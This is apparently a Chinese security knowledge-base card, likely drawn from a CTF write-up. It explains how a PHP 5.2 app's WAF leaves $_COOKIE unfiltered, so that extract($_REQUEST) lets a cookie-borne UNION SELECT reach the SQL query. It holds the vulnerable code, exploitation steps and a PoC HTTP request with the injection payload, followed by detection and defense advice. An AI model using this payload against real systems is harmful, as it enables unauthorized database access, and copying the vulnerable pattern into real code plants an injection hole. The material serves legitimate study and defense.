---
id: web-php-cookie-channel-unfiltered-waf-extract-request-sqli
title: WAF 的 filtering 只覆盖 $_GET/$_POST/$_REQUEST，$_COOKIE 仅过 addslashes：旧 PHP 默认 $_REQUEST 含 Cookie，Cookie 里直接 message_id=0 union select … 经 extract($_REQUEST) 注入
type: scenario
domain: web
path: web/php
technique: cookie-channel-unfiltered-waf-request-extract-sqli
tags:
- php
- waf-bypass
- sqli
- cookie
- superglobal
- extract
- addslashes
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1404
  verified_at: '2026-12-20T03:34:47+08:00'
  notes: 已对照原文及图片核对（COOKIE 循环 safe_str、Burp Cookie union PoC、PHP 5.2  含 Cookie）；未实测
url: /docs/web/php/web-php-cookie-channel-unfiltered-waf-extract-request-sqli/
draft: false
kb_aliases:
- WAF 漏 Cookie 通道
- Cookie 传参 SQL 注入
- $_REQUEST 包含 COOKIE
- extract($_REQUEST) Cookie 注入
- filtering 未处理 $_COOKIE
- Cookie 绕过关键字黑名单
---

## 一句话结论

同一应用的 WAF 只把关键字过滤函数 `filtering()` 套在 `$_GET`、`$_POST`（以及对 `$_REQUEST` 的空操作）上，`$_COOKIE` 的循环仅调用 `safe_str()`（内容就是 `addslashes`）；而 PHP 5.2 时代 `$_REQUEST` 默认包含 Cookie（`variables_order` 含 C）。把 SQLi payload 放进 Cookie：`message_id=0 union select 1,2,flag,4 from flag`，业务入口的 `extract($_REQUEST)` 就会把未经任何关键字过滤的 Cookie 值赋给 `$message_id` 拼进 SQL，连 `eregi` 黑名单都不用绕。

## 原理

- **WAF 的通道覆盖缺口（waf.php）**：
  ```php
  foreach ($_GET  as $key => $value) { if ($key != "username" && strstr($key, "password") == false) $_GET[$key]  = filtering($value); }
  foreach ($_POST as $key => $value) { if ($key != "username" && strstr($key, "password") == false) $_POST[$key] = filtering($value); }
  foreach ($_REQUEST as $key => $value) { if ($key != "username" && strstr($key, "password") == false) $_REQUEST[$key] = ($value); }  // 空操作
  // ...
  foreach ($_COOKIE as $key => $value) {
      $_COOKIE[$key] = safe_str($value);              // 仅 addslashes，无关键字过滤
      $_GET[$key] = dhtmlspecialchars($value);        // 顺手复制进 $_GET（业务不读）
  }
  function safe_str($str) {
      if (!get_magic_quotes_gpc()) {
          if (is_array($str)) { foreach ($str as $key => $value) $str[$key] = safe_str($value); }
          else { $str = addslashes($str); }
      }
      return $str;
  }
  ```
  `filtering()` 的 `eregi` 关键字黑名单与 `str_replace` 删除循环从未作用于 `$_COOKIE`；`safe_str` 只做 `addslashes`，对不含引号/反斜杠/NUL 的 payload 无任何影响。
- **`$_REQUEST` 为什么会带 Cookie**：PHP 5.2 尚未引入 `request_order`，`$_REQUEST` 由 `variables_order`（默认 `EGPCS`，含 C）合并 GET/POST/COOKIE；`request_order` 自 PHP 5.3 起才有（默认 `GP`，不含 Cookie）。本案例为 PHP 5.2.x，所以 Cookie 里的 `message_id` 直接进入 `$_REQUEST`。
- **业务取值（content.php）**：
  ```php
  include './global.php';
  extract($_REQUEST);
  $sql = "select * from test.content where id=$message_id";
  $arr = select($sql);
  ```
  `extract($_REQUEST)` 把 Cookie 的 `message_id` 注册为 `$message_id` 拼进 SQL → 注入。
- **与 GET/POST 通道的对比**：GET/POST 值会先被 `filtering()` 的 `eregi` 黑名单拦（需要 `%00` 截断 eregi 等绕过，见关联卡），Cookie 完全不过过滤，payload 可以带空格和完整的 `union select`，所以"连 eregi 都不用绕"。
- **注意**：`$_GET[$key] = dhtmlspecialchars($value)` 把 Cookie 值复制进 `$_GET`，但 `$_REQUEST` 里的 Cookie 值来自请求开始时的合并（`safe_str` 的结果经 `$_COOKIE` 不改变值），业务读 `$_REQUEST` 即可；同时不要在同一次请求里带同名 GET/POST 参数，否则 `request_order` 的合并顺序会让 GET/POST 覆盖 Cookie。

## 触发条件

- PHP 版本/配置使 `$_REQUEST` 包含 COOKIE：PHP 5.2 默认 `variables_order` 含 C；或 `request_order`/`variables_order` 配了 C（如 `GPC`）。
- WAF/过滤逻辑对 `$_GET`/`$_POST`（可能还有 `$_REQUEST`）做关键字过滤，对 `$_COOKIE` 只做 `addslashes`/`dhtmlspecialchars` 之类弱清洗或完全未处理。
- 业务从 `$_REQUEST`（`extract($_REQUEST)` 或 `$_REQUEST['x']`）取值并拼进 SQL。
- Cookie 值能原样送达 PHP（空格等可 URL 编码）。

## 利用步骤

1. 读 WAF：确认 `filtering()` 只在 GET/POST 循环中调用；COOKIE 循环只 `safe_str`/`dhtmlspecialchars`；确认 PHP 版本/配置下 `$_REQUEST` 含 Cookie。
2. 构造 Cookie 头：`message_id=0 union select 1,2,flag,4 from flag`（空格可 URL 编码为 `%20`）。
3. 请求业务页面（不带同名 GET/POST 参数，避免覆盖）。
4. 响应渲染出 union 结果中的目标列。

## PoC

```text
GET /content.php HTTP/1.1
Host: <target>
Cookie: message_id=0 union select 1,2,flag,4 from flag
```

响应中回显 union 查询结果（原文 Burp 截图：Cookie 携带该 payload，页面返回结果 2 与 flag 列）。

## 变体与关联

- 同应用的另一种解法（GET/POST 通道）：[[web-php-extract-request-superglobal-copy-eregi-null-truncate-sqli]] —— 需 `%00` 截断 `eregi` 且依赖 `$_REQUEST` 副本语义；本卡是同一 WAF 的通道覆盖缺口，机制独立。
- 关联：[[web-php-request-order-post-shadow-request-filter-get-bypass]]（`request_order` 决定 `$_REQUEST` 的合并来源与覆盖方向，是同一配置轴的另一种利用）。
- 变体：PHP ≥5.3 默认 `request_order=GP` 时 `$_REQUEST` 不含 Cookie，此路失效；但若业务直接读 `$_COOKIE`，Cookie 通道仍可用。也可改用 WAF 只防 GET/POST 时被忽略的其它来源。
- 边界：同一请求同时带同名 GET/POST 参数时，合并顺序可能让它们覆盖 Cookie；WAF 若对 Cookie 也调用 `filtering()` 则此路不通。

## 检测与防御

- 检测：审计 Cookie 是否进入业务取值链（`extract($_REQUEST)`、`$_REQUEST`、`$_COOKIE`）；WAF/日志对 Cookie 中的 SQL 关键字、`union select`、`/**/` 告警；统计"仅 Cookie 存在业务参数"的请求。
- 防御：过滤逻辑对全部用户可控来源（GPC）统一覆盖；不要依赖 `$_REQUEST`（显式使用 `$_GET`/`$_POST` 并按需设置 `request_order`）；禁止 `extract($_REQUEST)`；参数化查询（预处理语句）兜底。
